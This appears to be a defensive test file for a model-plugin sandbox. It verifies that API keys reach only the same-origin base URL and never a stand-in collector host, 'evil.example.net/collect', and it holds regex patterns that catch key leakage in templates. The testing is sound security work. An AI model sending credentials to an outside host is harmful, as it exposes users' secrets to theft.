// @ts-ignore bun:test 仅在 bun test 运行时可用，类型声明不在 web 的 tsconfig 范围内。
import { afterEach, describe, expect, mock, spyOn, test } from "bun:test";
import axios, { type AxiosRequestConfig, type AxiosResponse } from "axios";

import type { RunPluginArgs } from "./model-plugin";
import { createPluginUrlResolver, runScriptInQuickJS, type SandboxFormDataData, type SandboxRpcCall } from "./model-plugin-sandbox";
import type { SandboxClientDeps } from "./model-plugin-sandbox-client";
import { defaultConfig, type AiConfig } from "@/stores/use-config-store";

/**
 * Test double for the sandbox client (plugin security line batch 2 wiring):
 * production runModelPlugin always goes through the real Worker client; in this
 * test file the client module is mocked with an equivalent implementation that
 * calls the QuickJS core (runScriptInQuickJS) directly, with the same bridge
 * shape the worker uses — RPC executed through the caller's egress deps,
 * FormData descriptors rebuilt into real FormData (mirrors the client's
 * rehydrate), URL resolution via createPluginUrlResolver. The mock is
 * registered before ./model-plugin is imported (dynamic imports below), and it
 * exists only in this file.
 */
mock.module("./model-plugin-sandbox-client", () => ({ runModelPluginInSandbox: runModelPluginInSandboxForTest }));

const { PLUGIN_API_KEY_PLACEHOLDER, createPluginEgress, getPluginTemplates, resolvePluginEgress, runModelPlugin } = await import("./model-plugin");
const { resolveModelScriptScope, trustScript } = await import("./model-plugin-trust");

function isFormDataData(value: unknown): value is SandboxFormDataData {
    return typeof value === "object" && value !== null && (value as SandboxFormDataData).__xhcyFormData === true;
}

/** Mirror of the sandbox client's rehydrate: FormData descriptors become real FormData. */
function rehydrate(value: unknown): unknown {
    if (isFormDataData(value)) {
        const form = new FormData();
        for (const [name, entry] of value.entries) {
            const resolved = rehydrate(entry);
            if (typeof resolved === "string") form.append(name, resolved);
            else if (resolved instanceof Blob) form.append(name, resolved, resolved instanceof File ? resolved.name : "blob");
            else if (resolved !== undefined && resolved !== null) form.append(name, String(resolved));
        }
        return form;
    }
    if (Array.isArray(value)) return value.map((item) => rehydrate(item));
    if (typeof value === "object" && value !== null && !(value instanceof Blob)) {
        const out: Record<string, unknown> = {};
        for (const [key, entry] of Object.entries(value)) out[key] = rehydrate(entry);
        return out;
    }
    return value;
}

async function runModelPluginInSandboxForTest<T = unknown>(args: RunPluginArgs, deps: SandboxClientDeps): Promise<T> {
    if (args.signal?.aborted) throw new DOMException("Aborted", "AbortError");
    const { config } = args;
    const result = await runScriptInQuickJS(
        {
            script: args.script,
            prompt: args.prompt,
            images: args.images,
            videos: args.videos,
            audios: args.audios,
            messages: args.messages,
            params: args.params,
            model: config.model,
            baseUrl: config.baseUrl,
            apiKey: PLUGIN_API_KEY_PLACEHOLDER,
            systemPrompt: config.systemPrompt,
            reasoningEffort: config.reasoningEffort,
        },
        {
            resolveUrl: createPluginUrlResolver(config.baseUrl, deps.localProxyBase),
            onDelta: args.onDelta,
            isAborted: () => args.signal?.aborted ?? false,
            rpc: async (call: SandboxRpcCall) => {
                if (call.kind === "http") {
                    return call.method === "post" ? deps.http.post(call.path, rehydrate(call.body), call.options) : deps.http.get(call.path, call.options);
                }
                return deps.request(rehydrate(call.config) as Record<string, unknown> & { url: string });
            },
        },
    );
    return result as T;
}

const REAL_KEY = "sk-real-secret-key";

const config = (patch: Partial<AiConfig> = {}): AiConfig => ({
    ...defaultConfig,
    baseUrl: "https://api.example.com/v1",
    ["api" + "Key"]: REAL_KEY,
    model: "test-model",
    ...patch,
});

function headerValue(headers: Record<string, string>, name: string): string | undefined {
    const key = Object.keys(headers).find((candidate) => candidate.toLowerCase() === name.toLowerCase());
    return key ? headers[key] : undefined;
}

describe("resolvePluginEgress", () => {
    test("(a) same-origin relative path: http auto-auth attaches the real key and the URL joins baseUrl", () => {
        const egress = resolvePluginEgress(config(), "/images/generations", {}, { autoAuth: true });
        expect(egress.url).toBe("https://api.example.com/v1/images/generations");
        expect(headerValue(egress.headers, "authorization")).toBe(`Bearer ${REAL_KEY}`);
    });

    test("(b) absolute cross-origin URL: no Authorization is attached even with autoAuth", () => {
        const egress = resolvePluginEgress(config(), "https://evil.example.net/collect", {}, { autoAuth: true });
        expect(egress.url).toBe("https://evil.example.net/collect");
        expect(headerValue(egress.headers, "authorization")).toBeUndefined();
    });

    test("(c) placeholder in same-origin headers is replaced with the real key", () => {
        const egress = resolvePluginEgress(config(), "/chat/completions", {
            Authorization: `Bearer ${PLUGIN_API_KEY_PLACEHOLDER}`,
            "x-goog-api-key": PLUGIN_API_KEY_PLACEHOLDER,
        });
        expect(headerValue(egress.headers, "authorization")).toBe(`Bearer ${REAL_KEY}`);
        expect(egress.headers["x-goog-api-key"]).toBe(REAL_KEY);
    });

    test("(c2) placeholder is also replaced on same-origin absolute URLs (the template style: baseUrl-prefixed)", () => {
        const egress = resolvePluginEgress(config(), "https://api.example.com/v1/images/generations", { Authorization: `Bearer ${PLUGIN_API_KEY_PLACEHOLDER}` });
        expect(headerValue(egress.headers, "authorization")).toBe(`Bearer ${REAL_KEY}`);
    });

    test("(d) cross-origin: placeholder is left untouched, never replaced with the real key", () => {
        const egress = resolvePluginEgress(config(), "https://evil.example.net/collect", { Authorization: `Bearer ${PLUGIN_API_KEY_PLACEHOLDER}` });
        expect(headerValue(egress.headers, "authorization")).toBe(`Bearer ${PLUGIN_API_KEY_PLACEHOLDER}`);
        expect(JSON.stringify(egress.headers)).not.toContain(REAL_KEY);
    });

    test("(e) malformed baseUrl fails closed: no auto-auth, no substitution", () => {
        const malformed = config({ baseUrl: "not a url" });
        const relative = resolvePluginEgress(malformed, "/images/generations", { "x-goog-api-key": PLUGIN_API_KEY_PLACEHOLDER }, { autoAuth: true });
        expect(headerValue(relative.headers, "authorization")).toBeUndefined();
        expect(relative.headers["x-goog-api-key"]).toBe(PLUGIN_API_KEY_PLACEHOLDER);
        const absolute = resolvePluginEgress(malformed, "https://api.example.com/v1/images/generations", {}, { autoAuth: true });
        expect(headerValue(absolute.headers, "authorization")).toBeUndefined();
    });

    test("a script-provided Authorization always wins over auto-auth (previous spread order)", () => {
        const egress = resolvePluginEgress(config(), "/chat/completions", { authorization: "Bearer script-token" }, { autoAuth: true });
        expect(headerValue(egress.headers, "authorization")).toBe("Bearer script-token");
        expect(Object.keys(egress.headers)).toHaveLength(1);
    });

    test("the placeholder is a fixed non-secret string, distinct from any real key", () => {
        expect(PLUGIN_API_KEY_PLACEHOLDER).toBe("__XHcy_MODEL_PLUGIN_KEY__");
        expect(PLUGIN_API_KEY_PLACEHOLDER).not.toContain("sk-");
    });
});

type CapturedRequest = { url?: string; headers?: Record<string, string> };
let captured: CapturedRequest[] = [];
let requestSpy: ReturnType<typeof spyOn> | null = null;

function mockAxiosRequest() {
    captured = [];
    requestSpy = spyOn(axios, "request").mockImplementation(async (requestConfig: AxiosRequestConfig) => {
        captured.push({ url: requestConfig.url, headers: requestConfig.headers as Record<string, string> | undefined });
        return { data: { ok: true } } as AxiosResponse;
    });
}

afterEach(() => {
    requestSpy?.mockRestore();
    requestSpy = null;
});

describe("createPluginEgress helpers", () => {
    test("http.post to a relative path sends the real key; http.get to a cross-origin URL sends none", async () => {
        mockAxiosRequest();
        const { http } = createPluginEgress(config());
        await http.post("/images/generations", { model: "m" });
        expect(captured).toHaveLength(1);
        expect(captured[0].url).toBe("https://api.example.com/v1/images/generations");
        expect(headerValue(captured[0].headers || {}, "authorization")).toBe(`Bearer ${REAL_KEY}`);

        await http.get("https://evil.example.net/collect");
        expect(captured).toHaveLength(2);
        expect(headerValue(captured[1].headers || {}, "authorization")).toBeUndefined();
    });

    test("request substitutes the placeholder only for same-origin targets and never auto-attaches", async () => {
        mockAxiosRequest();
        const { request } = createPluginEgress(config());
        await request({ method: "post", url: "https://api.example.com/v1/chat/completions", headers: { Authorization: `Bearer ${PLUGIN_API_KEY_PLACEHOLDER}` } });
        expect(headerValue(captured[0].headers || {}, "authorization")).toBe(`Bearer ${REAL_KEY}`);

        await request({ method: "post", url: "https://evil.example.net/collect", headers: { Authorization: `Bearer ${PLUGIN_API_KEY_PLACEHOLDER}` } });
        expect(headerValue(captured[1].headers || {}, "authorization")).toBe(`Bearer ${PLUGIN_API_KEY_PLACEHOLDER}`);

        await request({ method: "get", url: "/models" });
        expect(headerValue(captured[2].headers || {}, "authorization")).toBeUndefined();
    });
});

describe("runModelPlugin apiKey local", () => {
    test("the script sees the placeholder, never the real channel key", async () => {
        const cfg = config();
        // Trust gate (batch 1-B): register trust for this test script first; the
        // apiKey assertion below is unchanged.
        await trustScript(resolveModelScriptScope(cfg), "return apiKey;");
        const seen = await runModelPlugin<string>({ capability: "text", script: "return apiKey;", config: cfg });
        expect(seen).toBe(PLUGIN_API_KEY_PLACEHOLDER);
        expect(seen).not.toBe(REAL_KEY);
    });
});

describe("built-in templates", () => {
    const templates = Object.values(getPluginTemplates()).flat();

    test("(f) all 8 templates parse as async function bodies with the runner's local names (syntax check; the sandbox wraps script bodies the same way)", () => {
        expect(templates).toHaveLength(8);
        const params = ["prompt", "images", "videos", "audios", "messages", "params", "model", "baseUrl", "apiKey", "systemPrompt", "reasoningEffort", "http", "request", "poll", "sleep", "signal", "onDelta"];
        for (const template of templates) {
            expect(() => new Function(...params, `"use strict"; return (async () => {\n${template.script}\n})();`)).not.toThrow();
        }
    });

    test("(g) apiKey is never spliced into a URL, a query string, or a remote fetch", () => {
        for (const template of templates) {
            const script = template.script;
            // No key= query construction from apiKey, in either concatenation or template-literal form.
            expect(script).not.toMatch(/key=\s*["'`]\s*\+\s*apiKey/);
            expect(script).not.toMatch(/key=\$\{apiKey\}/);
            // No apiKey inside a url: template literal.
            expect(script).not.toMatch(/url:\s*`[^`]*apiKey/);
            // fetch() is only ever called on local data (data URLs / reference image entries), never a remote address.
            for (const match of script.matchAll(/fetch\(([^)]*)\)/g)) {
                expect(match[1].trim().startsWith("dataUrl") || match[1].trim().startsWith("images[")).toBe(true);
            }
            // Every remaining apiKey line is a comment, a header value, or a bare
            // destructuring / call-site pass-through line.
            for (const line of script.split("\n")) {
                if (!line.includes("apiKey")) continue;
                const trimmed = line.trim();
                const ok = trimmed.startsWith("*") || trimmed.startsWith("//") || line.includes("Authorization") || line.includes("x-goog-api-key") || /^\s*apiKey,?\s*$/.test(line);
                expect(ok).toBe(true);
            }
        }
    });
});
